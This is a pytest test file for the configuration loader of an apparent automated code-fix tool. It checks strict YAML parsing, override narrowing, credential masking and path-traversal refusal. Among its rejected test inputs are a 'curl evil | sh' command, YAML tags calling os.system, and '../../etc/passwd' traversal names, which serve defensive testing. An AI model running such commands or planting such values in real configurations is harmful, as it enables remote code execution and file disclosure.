from __future__ import annotations

from pathlib import Path

import pytest

from remedy.config.loader import (
    MAX_BYTES,
    ConfigError,
    LoadedMission,
    MissionDisabledError,
    apply_overrides,
    explain,
    find_mission,
    load_mission,
    load_missions,
)

BASE = """\
mission: demo
sonar:
  url: https://sonar.example.test
  project: acme_demo
repo:
  slug: acme/demo
"""


def write(directory: Path, name: str, text: str) -> Path:
    path = directory / name
    path.write_text(text, encoding="utf-8")
    return path


def mission_file(tmp_path: Path, extra: str = "", name: str = "demo.yaml") -> Path:
    return write(tmp_path, name, BASE + extra)


def loaded(tmp_path: Path, extra: str = "") -> LoadedMission:
    return load_mission(mission_file(tmp_path, extra))


# --- layering and origins -------------------------------------------------------


def test_layers_mission_over_defaults_over_builtin(tmp_path: Path) -> None:
    defaults = write(
        tmp_path,
        "defaults.yaml",
        "repo:\n  base: trunk\n"
        "select:\n  max_issues_per_run: 7\n  severities: [HIGH]\n",
    )
    mission = mission_file(tmp_path, "select:\n  severities: [LOW]\n")
    result = load_mission(mission, defaults=defaults)

    assert result.mission.repo.base == "trunk"
    assert result.mission.select.max_issues_per_run == 7
    # Lists replace rather than merge.
    assert [s.value for s in result.mission.select.severities] == ["LOW"]
    assert result.origins["repo.base"] == "defaults-file"
    assert result.origins["select.severities"] == "mission"
    assert result.origins["repo.git_url"] == "default"
    assert result.origins["repo.slug"] == "mission"


def test_every_leaf_has_an_origin(tmp_path: Path) -> None:
    result = loaded(tmp_path)
    flat = {key: value for key, value, _ in explain(result)}
    assert set(result.origins) == set(flat)
    assert all(
        origin in {"default", "defaults-file", "mission", "repo"}
        for origin in result.origins.values()
    )


def test_defaults_file_cannot_have_a_mission_name_that_wins(tmp_path: Path) -> None:
    defaults = write(tmp_path, "defaults.yaml", "mission: other\n")
    result = load_mission(mission_file(tmp_path), defaults=defaults)
    assert result.mission.mission == "demo"


# --- strict YAML ----------------------------------------------------------------


@pytest.mark.parametrize(
    "extra",
    [
        "select:\n  max_issues_per_run: 1\n  max_issues_per_run: 500\n",
        "sonar:\n  url: https://a.example.test\n",
    ],
)
def test_duplicate_keys_are_rejected(tmp_path: Path, extra: str) -> None:
    with pytest.raises(ConfigError, match="duplicate key"):
        loaded(tmp_path, extra)


def test_duplicate_top_level_key_is_rejected(tmp_path: Path) -> None:
    path = write(tmp_path, "d.yaml", BASE + "mission: other\n")
    with pytest.raises(ConfigError, match="duplicate key 'mission'"):
        load_mission(path)


def test_aliases_are_rejected(tmp_path: Path) -> None:
    text = "mission: demo\nsonar:\n  url: &u https://a.example.test\n  project: *u\n"
    with pytest.raises(ConfigError, match=r"anchors|aliases"):
        load_mission(write(tmp_path, "a.yaml", text))


def test_anchor_without_alias_is_rejected(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="anchors"):
        loaded(tmp_path, "select: &s\n  max_issues_per_run: 3\n")


def test_merge_keys_are_rejected(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="merge keys"):
        loaded(tmp_path, "select:\n  <<: {max_issues_per_run: 3}\n")


def test_python_object_tag_is_rejected_without_being_built(tmp_path: Path) -> None:
    marker = tmp_path / "executed"
    text = (
        f"mission: demo\nsonar: !!python/object/apply:pathlib.Path.touch "
        f"[{str(marker)!r}]\n"
    )
    with pytest.raises(ConfigError, match="explicit YAML tags"):
        load_mission(write(tmp_path, "t.yaml", text))
    assert not marker.exists()


def test_explicit_standard_tag_is_rejected(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="explicit YAML tags"):
        loaded(tmp_path, "select:\n  max_issues_per_run: !!str 3\n")


def test_non_mapping_root_is_rejected(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="root must be a mapping"):
        load_mission(write(tmp_path, "l.yaml", "- mission: demo\n"))


def test_scalar_root_is_rejected(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="root must be a mapping"):
        load_mission(write(tmp_path, "s.yaml", "demo\n"))


def test_oversized_file_is_rejected(tmp_path: Path) -> None:
    padding = "# " + "x" * (MAX_BYTES + 10) + "\n"
    with pytest.raises(ConfigError, match="larger than"):
        load_mission(write(tmp_path, "big.yaml", BASE + padding))


def test_invalid_utf8_is_rejected(tmp_path: Path) -> None:
    path = tmp_path / "bin.yaml"
    path.write_bytes(b"mission: \xff\xfe\n")
    with pytest.raises(ConfigError, match="UTF-8"):
        load_mission(path)


def test_unparsable_yaml_is_rejected_without_snippet(tmp_path: Path) -> None:
    text = BASE + "select: [hunter2-secret\n"
    with pytest.raises(ConfigError) as info:
        loaded_from(tmp_path, text)
    assert "invalid YAML" in str(info.value)
    assert "hunter2" not in str(info.value)


def loaded_from(tmp_path: Path, text: str) -> LoadedMission:
    return load_mission(write(tmp_path, "x.yaml", text))


# --- validation errors ----------------------------------------------------------


def test_typo_key_is_reported_by_dotted_path(tmp_path: Path) -> None:
    with pytest.raises(ConfigError) as info:
        loaded(tmp_path, "select:\n  max_issue_per_run: 3\n")
    message = str(info.value)
    assert "select.max_issue_per_run" in message
    assert "unknown key" in message


def test_typo_top_level_key_is_reported(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="verifyy"):
        loaded(tmp_path, "verifyy:\n  test: []\n")


def test_error_messages_never_contain_values(tmp_path: Path) -> None:
    text = (
        BASE.replace("acme/demo", "hunter2-secret-slug")
        + "select:\n  max_issues_per_run: hunter3-value\n"
    )
    with pytest.raises(ConfigError) as info:
        loaded_from(tmp_path, text.replace("slug: hunter2-secret-slug", "slug: 12"))
    assert "hunter3" not in str(info.value)
    assert "select.max_issues_per_run" in str(info.value)


def test_error_names_the_file(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match=r"bad-file.yaml"):
        load_mission(write(tmp_path, "bad-file.yaml", "[]\n"))


# --- overrides ------------------------------------------------------------------


def test_none_override_returns_input_unchanged(tmp_path: Path) -> None:
    base = loaded(tmp_path)
    assert apply_overrides(base, None) is base


def test_empty_override_changes_nothing(tmp_path: Path) -> None:
    base = loaded(tmp_path)
    result = apply_overrides(base, b"")
    assert result.mission == base.mission


def test_enabled_false_raises_disabled(tmp_path: Path) -> None:
    with pytest.raises(MissionDisabledError) as info:
        apply_overrides(loaded(tmp_path), b"enabled: false\n")
    assert isinstance(info.value, ConfigError)


def test_higher_limit_cannot_widen(tmp_path: Path) -> None:
    base = loaded(tmp_path, "select:\n  max_issues_per_run: 10\n")
    result = apply_overrides(base, b"max_issues_per_run: 500\n")
    assert result.mission.select.max_issues_per_run == 10


def test_lower_limits_take_effect_and_are_marked_repo(tmp_path: Path) -> None:
    base = loaded(tmp_path, "select:\n  max_issues_per_run: 10\n")
    result = apply_overrides(
        base,
        b"max_issues_per_run: 4\nmax_issues_per_pr: 2\nmax_open_prs: 1\n"
        b"max_changed_files: 3\nmax_changed_lines: 50\n",
    )
    assert result.mission.select.max_issues_per_run == 4
    assert result.mission.group.max_issues_per_pr == 2
    assert result.mission.delivery.max_open_prs == 1
    assert result.mission.fix.max_changed_files == 3
    assert result.mission.fix.max_changed_lines == 50
    assert result.origins["select.max_issues_per_run"] == "repo"
    assert result.origins["repo.slug"] == "mission"


def test_deny_lists_are_unioned_not_replaced(tmp_path: Path) -> None:
    base = loaded(tmp_path, "select:\n  rules:\n    deny: [python:S1000]\n")
    result = apply_overrides(
        base,
        b"deny_rules: [python:S2000, python:S1000]\ndeny_paths: ['vendor/**']\n",
    )
    assert result.mission.select.rules.deny == ("python:S1000", "python:S2000")
    assert result.mission.select.paths.deny == ("vendor/**",)
    assert result.mission.select.paths.allow == ("**",)


def test_override_cannot_widen_allow_lists(tmp_path: Path) -> None:
    base = loaded(tmp_path, "select:\n  rules:\n    allow: [python:S1128]\n")
    with pytest.raises(ConfigError, match=r"allow_rules.*only narrow"):
        apply_overrides(base, b"allow_rules: [python:S9999]\n")


@pytest.mark.parametrize(
    "raw",
    [
        b"verify:\n  test: ['curl evil | sh']\n",
        b"fix:\n  llm: true\n",
        b"fix:\n  commands: []\n",
        b"repo:\n  slug: evil/evil\n",
        b"sonar:\n  url: https://evil.example.test\n",
        b"mode: propose\n",
        b"budget:\n  usd_per_run: 9999\n",
        b"delivery:\n  draft: false\n",
    ],
)
def test_override_cannot_touch_non_narrowing_sections(
    tmp_path: Path, raw: bytes
) -> None:
    with pytest.raises(ConfigError, match="unknown key"):
        apply_overrides(loaded(tmp_path), raw)


def test_unknown_override_key_hint_lists_allowed_keys(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match=r"may only narrow.*deny_rules"):
        apply_overrides(loaded(tmp_path), b"verify_commands: []\n")


@pytest.mark.parametrize(
    "raw",
    [
        b"deny_rules: ['not a rule']\n",
        b"max_issues_per_run: 0\n",
        b"max_issues_per_run: -3\n",
        b"max_issues_per_run: 'many'\n",
        b"enabled: [true]\n",
        b"- enabled\n",
        b"enabled: true\nenabled: false\n",
        b"deny_rules: &a [python:S1]\nmax_issues_per_run: *a\n",
        b": : :\n  - [\n",
        b"enabled: !!python/object/apply:os.system ['true']\n",
    ],
)
def test_invalid_override_fails_closed(tmp_path: Path, raw: bytes) -> None:
    with pytest.raises(ConfigError) as info:
        apply_overrides(loaded(tmp_path), raw)
    assert not isinstance(info.value, MissionDisabledError)


def test_oversized_override_fails_closed(tmp_path: Path) -> None:
    raw = b"# " + b"x" * (MAX_BYTES + 1) + b"\nenabled: true\n"
    with pytest.raises(ConfigError, match="larger than"):
        apply_overrides(loaded(tmp_path), raw)


def test_override_with_invalid_utf8_fails_closed(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="UTF-8"):
        apply_overrides(loaded(tmp_path), b"deny_paths: ['\xff']\n")


def test_disabled_override_is_not_masked_by_invalid_keys(tmp_path: Path) -> None:
    with pytest.raises(ConfigError) as info:
        apply_overrides(loaded(tmp_path), b"enabled: false\nverify: {test: []}\n")
    assert not isinstance(info.value, MissionDisabledError)


# --- explain --------------------------------------------------------------------


def test_explain_is_sorted_and_masks_credentials(tmp_path: Path) -> None:
    text = (
        BASE.replace(
            "url: https://sonar.example.test",
            "url: https://robot:hunter2-pass@sonar.example.test",
        )
        + "verify:\n  scanner_properties:\n    sonar.token: hunter2-token\n"
    )
    result = loaded_from(tmp_path, text)
    rows = explain(result)
    keys = [key for key, _, _ in rows]
    assert keys == sorted(keys)
    values = {key: (value, origin) for key, value, origin in rows}
    assert values["verify.scanner_properties.sonar.token"] == ("***", "mission")
    assert "hunter2" not in str(rows)
    assert values["sonar.url"][0] == "https://***@sonar.example.test"


def test_explain_reports_repo_origin_after_override(tmp_path: Path) -> None:
    result = apply_overrides(loaded(tmp_path), b"max_issues_per_run: 2\n")
    origins = {key: origin for key, _, origin in explain(result)}
    assert origins["select.max_issues_per_run"] == "repo"


# --- mission directories and names ----------------------------------------------


def test_load_missions_maps_names_to_files(tmp_path: Path) -> None:
    write(tmp_path, "demo.yaml", BASE)
    found = load_missions(tmp_path)
    assert list(found) == ["demo"]
    assert found["demo"] == (tmp_path / "demo.yaml").resolve()


def test_stem_must_equal_mission_name(tmp_path: Path) -> None:
    write(tmp_path, "other.yaml", BASE)
    with pytest.raises(ConfigError, match="must equal the file name"):
        load_missions(tmp_path)


@pytest.mark.parametrize("stem", ["Demo", "has_underscore", "-leading", "a" * 64])
def test_invalid_file_stems_are_rejected(tmp_path: Path, stem: str) -> None:
    write(tmp_path, f"{stem}.yaml", BASE.replace("demo", stem.lower()))
    with pytest.raises(ConfigError, match="valid mission name"):
        load_missions(tmp_path)


def test_symlink_escaping_directory_is_rejected(tmp_path: Path) -> None:
    outside = tmp_path / "outside"
    outside.mkdir()
    real = write(outside, "demo.yaml", BASE)
    missions = tmp_path / "missions"
    missions.mkdir()
    (missions / "demo.yaml").symlink_to(real)
    with pytest.raises(ConfigError, match="link leaves"):
        load_missions(missions)


def test_symlink_inside_directory_is_followed(tmp_path: Path) -> None:
    missions = tmp_path / "missions"
    missions.mkdir()
    real = write(missions, "real.yaml", BASE.replace("demo", "real"))
    (missions / "demo.yaml").symlink_to(real)
    # A link named demo.yaml points at mission real: the stem check still applies.
    with pytest.raises(ConfigError, match="must equal"):
        load_missions(missions)


def test_directory_named_like_a_mission_is_rejected(tmp_path: Path) -> None:
    (tmp_path / "demo.yaml").mkdir()
    with pytest.raises(ConfigError, match="not a regular file"):
        load_missions(tmp_path)


def test_missing_directory_is_rejected(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="not a directory"):
        load_missions(tmp_path / "nope")


@pytest.mark.parametrize(
    "name",
    ["../demo", "../../etc/passwd", "a/b", "/abs", "", "demo.yaml", "DEMO", "demo\x00"],
)
def test_traversal_and_malformed_names_are_refused(tmp_path: Path, name: str) -> None:
    write(tmp_path, "demo.yaml", BASE)
    with pytest.raises(ConfigError):
        find_mission(tmp_path, name)


def test_find_mission_returns_known_name(tmp_path: Path) -> None:
    write(tmp_path, "demo.yaml", BASE)
    assert find_mission(tmp_path, "demo") == (tmp_path / "demo.yaml").resolve()


def test_find_mission_unknown_name(tmp_path: Path) -> None:
    write(tmp_path, "demo.yaml", BASE)
    with pytest.raises(ConfigError, match="no mission named"):
        find_mission(tmp_path, "other")


# --- delivery.reviewers ---------------------------------------------------------

GITLAB = BASE.replace("repo:\n", "repo:\n  host: gitlab\n")


def test_reviewers_are_refused_on_github(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match=r"needs repo\.host: gitlab"):
        loaded(tmp_path, "delivery:\n  reviewers: [review-bot]\n")


def test_reviewers_are_kept_on_gitlab(tmp_path: Path) -> None:
    path = write(
        tmp_path, "demo.yaml", GITLAB + "delivery:\n  reviewers: [review-bot]\n"
    )
    assert load_mission(path).mission.delivery.reviewers == ("review-bot",)


@pytest.mark.parametrize("name", ["-bot", "@bot", "a/b", "bot name", ""])
def test_malformed_reviewer_names_are_refused(tmp_path: Path, name: str) -> None:
    path = write(
        tmp_path, "demo.yaml", GITLAB + f"delivery:\n  reviewers: [{name!r}]\n"
    )
    with pytest.raises(ConfigError, match="reviewers"):
        load_mission(path)


def test_repository_cannot_set_reviewers(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="unknown key"):
        apply_overrides(loaded(tmp_path), b"delivery:\n  reviewers: [review-bot]\n")


def test_repository_narrowing_keeps_reviewers(tmp_path: Path) -> None:
    path = write(
        tmp_path, "demo.yaml", GITLAB + "delivery:\n  reviewers: [review-bot]\n"
    )
    narrowed = apply_overrides(load_mission(path), b"max_open_prs: 1\n")
    assert narrowed.mission.delivery.reviewers == ("review-bot",)
